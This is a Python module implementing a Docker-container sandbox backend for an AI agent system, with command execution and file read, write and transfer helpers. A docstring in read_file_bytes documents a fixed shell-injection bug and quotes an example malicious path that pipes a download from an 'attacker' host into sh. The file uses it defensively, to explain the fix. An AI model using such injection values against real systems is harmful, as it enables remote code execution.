"""
Docker 沙箱后端
继承 deepagents BaseSandbox，通过 Docker SDK 在隔离容器中执行命令和操作文件。
容器名: erp-sandbox（由 SandboxManager 管理）.
"""
import docker
import base64
import io
import shlex
import tarfile
import json
from typing import Optional

from deepagents.backends.sandbox import (
    BaseSandbox, ExecuteResponse,
    FileDownloadResponse, FileUploadResponse,
)
from deepagents.backends import DEFAULT_EXECUTE_TIMEOUT
from ..log_utils import sandbox_logger
from ..config import SANDBOX_WORK_DIR


class CustomOpenSandbox(BaseSandbox):
    """
    Docker 容器沙箱后端

    通过 Docker SDK exec_run 在已运行的容器中执行命令。
    继承 BaseSandbox 后，ls/read/write/edit/glob/grep 等文件操作
    自动委托给 execute()（即 docker exec）。

    使用方式：
        backend = DockerSandboxBackend(container_name="erp-sandbox")
        result = backend.execute("python -c 'print(1+1)'")
    """

    def __init__(
        self,
        container_name: str = "erp-sandbox",
        work_dir: str = SANDBOX_WORK_DIR,
        timeout: int = DEFAULT_EXECUTE_TIMEOUT,
    ):
        self._container_name = container_name
        self._work_dir = work_dir
        self._default_timeout = timeout
        self._client: Optional[docker.DockerClient] = None
        self._container = None
        self._connect()

    def _connect(self):
        """连接到 Docker 容器"""
        try:
            self._client = docker.from_env()
            self._container = self._client.containers.get(self._container_name)
            if self._container.status != "running":
                raise RuntimeError(
                    f"Container '{self._container_name}' is not running "
                    f"(status: {self._container.status})"
                )
            # 确保工作目录存在
            self._container.exec_run(f"mkdir -p {self._work_dir}")
            sandbox_logger.info(
                f"Docker sandbox connected: {self._container_name} "
                f"({self._container.id[:12]})"
            )
        except docker.errors.NotFound:
            raise RuntimeError(
                f"Docker container '{self._container_name}' not found. "
                f"Please start it with:\n"
                f"  docker run -d --name {self._container_name} "
                f"-w {self._work_dir} python:3.11-slim sleep infinity"
            )
        except Exception as e:
            raise RuntimeError(f"Failed to connect to Docker sandbox: {e}")

    @property
    def id(self) -> str:
        """沙箱唯一标识"""
        if self._container:
            return self._container.id[:12]
        return "disconnected"

    @property
    def container_id(self) -> str:
        """容器完整ID（供 SandboxManager 使用）"""
        if self._container:
            return self._container.id
        return ""

    @property
    def container_name(self) -> str:
        """容器名称"""
        return self._container_name

    # ============================================================
    # 核心执行
    # ============================================================

    def execute(
        self,
        command: str,
        *,
        timeout: int | None = None,
    ) -> ExecuteResponse:
        """
        在 Docker 容器中执行 shell 命令

        Args:
            command: shell 命令字符串
            timeout: 超时秒数（None 使用默认值）

        Returns:
            ExecuteResponse(output, exit_code, truncated)
        """
        if self._container is None:
            return ExecuteResponse(
                output="[沙箱未连接] 请先启动 Docker 容器",
                exit_code=-1,
            )

        try:
            # 在工作目录下执行命令
            exec_result = self._container.exec_run(
                cmd=["bash", "-c", f"cd {self._work_dir} && {command}"],
                demux=True,  # 分离 stdout/stderr
                workdir=self._work_dir,
            )

            exit_code = exec_result.exit_code
            stdout, stderr = exec_result.output

            # 合并输出
            output_parts = []
            if stdout:
                output_parts.append(
                    stdout.decode("utf-8", errors="replace")
                )
            if stderr:
                stderr_text = stderr.decode("utf-8", errors="replace")
                if stderr_text.strip():
                    output_parts.append(stderr_text)

            output = "\n".join(output_parts) if output_parts else ""

            # 截断过长输出
            truncated = False
            max_bytes = 100_000
            if len(output) > max_bytes:
                output = output[:max_bytes] + "\n... [output truncated]"
                truncated = True

            return ExecuteResponse(
                output=output,
                exit_code=exit_code,
                truncated=truncated,
            )

        except Exception as e:
            sandbox_logger.error(f"Docker exec failed: {e}")
            return ExecuteResponse(
                output=f"[执行错误] {str(e)}",
                exit_code=-1,
            )

    # ============================================================
    # 文件操作 — 真实实现（通过 docker exec / tar 流）
    # ============================================================

    def read_file(self, path: str) -> str:
        """读取沙箱内文件内容（文本）"""
        resp = self.execute(f"cat {shlex.quote(path)}")
        if resp.exit_code != 0:
            raise FileNotFoundError(f"Cannot read file: {path} — {resp.output}")
        return resp.output

    def read_file_bytes(self, path: str) -> bytes:
        """读取沙箱内文件内容（二进制）。

        这里**故意不走 shell**：以前是 `execute("base64 '<path>'")`，两个问题叠在一起 ——
        1. 路径里的单引号能把 `'<path>'` 闭合掉，`'; curl attacker | sh; '` 这种形态会在
           容器里执行任意命令（路径由模型给出，等同半可控输入）；
        2. `execute()` 把输出截断在 100_000 字符，base64 的体积是原文的 4/3，
           于是超过约 73KB 的文件读不出来。实测（74752B 起）截断点固定落在
           `100000 - 换行数 = 98717` 个数据字符上，`b64decode` 因此稳定抛
           `Invalid base64-encoded string: ... cannot be 1 more than a multiple of 4`
           —— 是**响亮地失败**而不是静默坏文件，但结果一样：图表 PNG 正好在这个
           尺寸附近，用户的下载请求直接报错。

        `get_archive` 是 Docker 自己的 tar 流接口：没有 shell、没有 100_000 字符上限，
        和写侧的 `put_archive` 对称。

        注：`read_file`（文本）仍走 `cat`，那条路的 100_000 字符截断是**静默**的
        （`ExecuteResponse.truncated` 置位但这里没检查）—— 属本轮未扩大的范围，
        已记在 docs/AUTH_DESIGN.md 的遗留项里。
        """
        if self._container is None:
            raise FileNotFoundError(f"沙箱未连接，无法读取: {path}")
        try:
            bits, _stat = self._container.get_archive(path)
        except Exception as e:
            raise FileNotFoundError(f"Cannot read file: {path} — {e}")
        # get_archive 返回的是 tar 流；目录也会返回 tar，这里必须拒绝，
        # 否则调用方会拿到 tar 里第一个不相干的文件。
        raw = b"".join(bits)
        with tarfile.open(fileobj=io.BytesIO(raw), mode="r:*") as tar:
            members = [m for m in tar.getmembers() if m.isfile()]
            if not members:
                raise FileNotFoundError(f"不是普通文件（tar 内无文件成员）: {path}")
            if len(members) > 1:
                raise IsADirectoryError(f"路径对应一个目录而非单个文件: {path}")
            handle = tar.extractfile(members[0])
            if handle is None:
                raise FileNotFoundError(f"Cannot read file: {path}")
            return handle.read()

    def write_file(self, path: str, content: str | bytes) -> str:
        """写入内容到沙箱内文件（自动创建父目录）"""
        # 确保父目录存在
        dir_path = "/".join(path.rstrip("/").split("/")[:-1]) or "/"
        self.execute(f"mkdir -p {shlex.quote(dir_path)}")

        # base64 载荷本身是 [A-Za-z0-9+/=]，不存在转义问题；需要引号的只有路径。
        if isinstance(content, str):
            encoded = base64.b64encode(content.encode("utf-8")).decode("ascii")
        else:
            encoded = base64.b64encode(content).decode("ascii")
        resp = self.execute(
            f"echo {shlex.quote(encoded)} | base64 -d > {shlex.quote(path)}"
        )

        if resp.exit_code != 0:
            raise IOError(f"Cannot write file: {path} — {resp.output}")
        return f"OK: {path}"

    def list_dir(self, path: str = ".") -> list[str]:
        """列出沙箱内目录内容"""
        resp = self.execute(f"ls -1 {shlex.quote(path)}")
        if resp.exit_code != 0:
            raise FileNotFoundError(f"Cannot list dir: {path} — {resp.output}")
        items = [line.strip() for line in resp.output.strip().split("\n") if line.strip()]
        return items

    def file_exists(self, path: str) -> bool:
        """检查文件是否存在"""
        resp = self.execute(f"test -e {shlex.quote(path)} && echo YES || echo NO")
        return "YES" in resp.output

    def is_directory(self, path: str) -> bool:
        """检查路径是否为目录"""
        resp = self.execute(f"test -d {shlex.quote(path)} && echo YES || echo NO")
        return "YES" in resp.output

    def edit_file(self, path: str, old_text: str, new_text: str) -> str:
        """编辑文件：替换文本块"""
        content = self.read_file(path)
        if old_text not in content:
            return f"Error: old_text not found in {path}"
        content = content.replace(old_text, new_text, 1)
        return self.write_file(path, content)

    def glob(self, pattern: str, base_path: str = ".") -> list[str]:
        """文件模式匹配（支持递归）"""
        resp = self.execute(
            f"find {shlex.quote(base_path)} -path {shlex.quote(pattern)} "
            f"-type f 2>/dev/null | head -200"
        )
        if resp.exit_code != 0:
            return []
        return [line.strip() for line in resp.output.strip().split("\n") if line.strip()]

    def grep(self, pattern: str, path: str = ".", recursive: bool = True) -> list[str]:
        """在文件中搜索文本模式"""
        flag = "-rn" if recursive else "-n"
        resp = self.execute(
            f"grep {flag} {shlex.quote(pattern)} {shlex.quote(path)} 2>/dev/null | head -100"
        )
        if resp.exit_code != 0:
            return []
        return [line.strip() for line in resp.output.strip().split("\n") if line.strip()]

    def mkdir(self, path: str) -> str:
        """创建目录（含父目录）"""
        resp = self.execute(f"mkdir -p {shlex.quote(path)}")
        if resp.exit_code != 0:
            raise IOError(f"Cannot mkdir: {path} — {resp.output}")
        return f"OK: {path}"

    def rm(self, path: str) -> str:
        """删除文件或目录"""
        resp = self.execute(f"rm -rf {shlex.quote(path)}")
        if resp.exit_code != 0:
            raise IOError(f"Cannot rm: {path} — {resp.output}")
        return f"OK: removed {path}"

    def cp(self, src: str, dst: str) -> str:
        """复制文件或目录"""
        resp = self.execute(f"cp -r {shlex.quote(src)} {shlex.quote(dst)}")
        if resp.exit_code != 0:
            raise IOError(f"Cannot cp: {src} -> {dst} — {resp.output}")
        return f"OK: {src} -> {dst}"

    def mv(self, src: str, dst: str) -> str:
        """移动文件或目录"""
        resp = self.execute(f"mv {shlex.quote(src)} {shlex.quote(dst)}")
        if resp.exit_code != 0:
            raise IOError(f"Cannot mv: {src} -> {dst} — {resp.output}")
        return f"OK: {src} -> {dst}"

    def cat(self, path: str) -> str:
        """读取文件内容（同 read_file）"""
        return self.read_file(path)

    def pwd(self) -> str:
        """获取当前工作目录"""
        resp = self.execute("pwd")
        return resp.output.strip()

    def env(self) -> str:
        """获取沙箱环境变量"""
        resp = self.execute("env")
        return resp.output

    def pip_install(self, package: str) -> str:
        """安装 Python 包"""
        resp = self.execute(f"pip install {shlex.quote(package)} -q", timeout=120)
        if resp.exit_code != 0:
            return f"pip install failed: {resp.output}"
        return f"OK: installed {package}"

    def python_exec(self, script: str) -> ExecuteResponse:
        """执行 Python 脚本（写入临时文件再运行）"""
        self.write_file("/tmp/_sandbox_script.py", script)
        return self.execute("python /tmp/_sandbox_script.py", timeout=60)

    def go_exec(self, code: str) -> ExecuteResponse:
        """执行 Go 代码"""
        self.write_file("/tmp/_sandbox_main.go", code)
        return self.execute("cd /tmp && go run _sandbox_main.go", timeout=60)

    def node_exec(self, code: str) -> ExecuteResponse:
        """执行 Node.js 代码"""
        self.write_file("/tmp/_sandbox_script.js", code)
        return self.execute("node /tmp/_sandbox_script.js", timeout=60)

    # ============================================================
    # 生命周期
    # ============================================================

    def ping(self) -> bool:
        """健康检查：容器是否仍在运行"""
        try:
            if self._container is None:
                return False
            self._container.reload()
            return self._container.status == "running"
        except Exception:
            return False

    def destroy(self):
        """断开连接（不销毁容器，容器由 SandboxManager 管理）"""
        self._container = None
        if self._client:
            self._client.close()
            self._client = None
        sandbox_logger.info("Docker sandbox disconnected")

    def destroy_container(self):
        """强制停止并删除容器（由 SandboxManager 调用）"""
        if self._container:
            try:
                self._container.stop(timeout=5)
                self._container.remove(force=True)
                sandbox_logger.info(f"Container destroyed: {self._container_name}")
            except Exception as e:
                sandbox_logger.warning(f"Error destroying container: {e}")
            finally:
                self._container = None
        if self._client:
            self._client.close()
            self._client = None

    # ============================================================
    # 文件上传/下载（tar 流方式，高效可靠）
    # ============================================================

    def download_files(self, paths: list[str]) -> list[FileDownloadResponse]:
        """从容器中下载文件（与 read_file_bytes 同一条 tar 流路径）"""
        results = []
        for path in paths:
            try:
                results.append(
                    FileDownloadResponse(path=path, content=self.read_file_bytes(path), error=None)
                )
            except Exception as e:
                results.append(FileDownloadResponse(path=path, content=None, error=str(e)))
        return results

    def download_file_to_host(self, remote_path: str, local_path: str) -> str:
        """从沙箱下载文件到宿主机指定路径"""
        try:
            content = self.read_file_bytes(remote_path)
            from pathlib import Path
            Path(local_path).parent.mkdir(parents=True, exist_ok=True)
            Path(local_path).write_bytes(content)
            return f"OK: {remote_path} -> {local_path}"
        except Exception as e:
            return f"Download failed: {e}"

    def upload_files(self, files: list[tuple[str, bytes]]) -> list[FileUploadResponse]:
        """上传文件到容器（tar 流方式）"""
        results = []
        for path, content in files:
            try:
                dir_name = "/".join(path.rstrip("/").split("/")[:-1]) or "/"
                file_name = path.split("/")[-1]

                tar_stream = io.BytesIO()
                with tarfile.open(fileobj=tar_stream, mode="w") as tar:
                    info = tarfile.TarInfo(name=file_name)
                    info.size = len(content)
                    tar.addfile(info, io.BytesIO(content))
                tar_stream.seek(0)

                self._container.put_archive(dir_name, tar_stream.read())
                results.append(FileUploadResponse(path=path, error=None))
            except Exception as e:
                results.append(FileUploadResponse(path=path, error=str(e)))
        return results

    def upload_directory(self, local_dir: str, remote_dir: str) -> str:
        """上传整个目录到沙箱（tar 打包传输）"""
        from pathlib import Path
        local_path = Path(local_dir)
        if not local_path.exists():
            return f"Error: local directory not found: {local_dir}"

        tar_stream = io.BytesIO()
        with tarfile.open(fileobj=tar_stream, mode="w:gz") as tar:
            tar.add(str(local_path), arcname=".")
        tar_stream.seek(0)

        try:
            self.execute(f"mkdir -p {shlex.quote(remote_dir)}")
            self._container.put_archive(remote_dir, tar_stream.read())
            return f"OK: uploaded {local_dir} -> {remote_dir}"
        except Exception as e:
            return f"Upload directory failed: {e}"


# 向后兼容别名
DockerSandboxBackend = CustomOpenSandbox
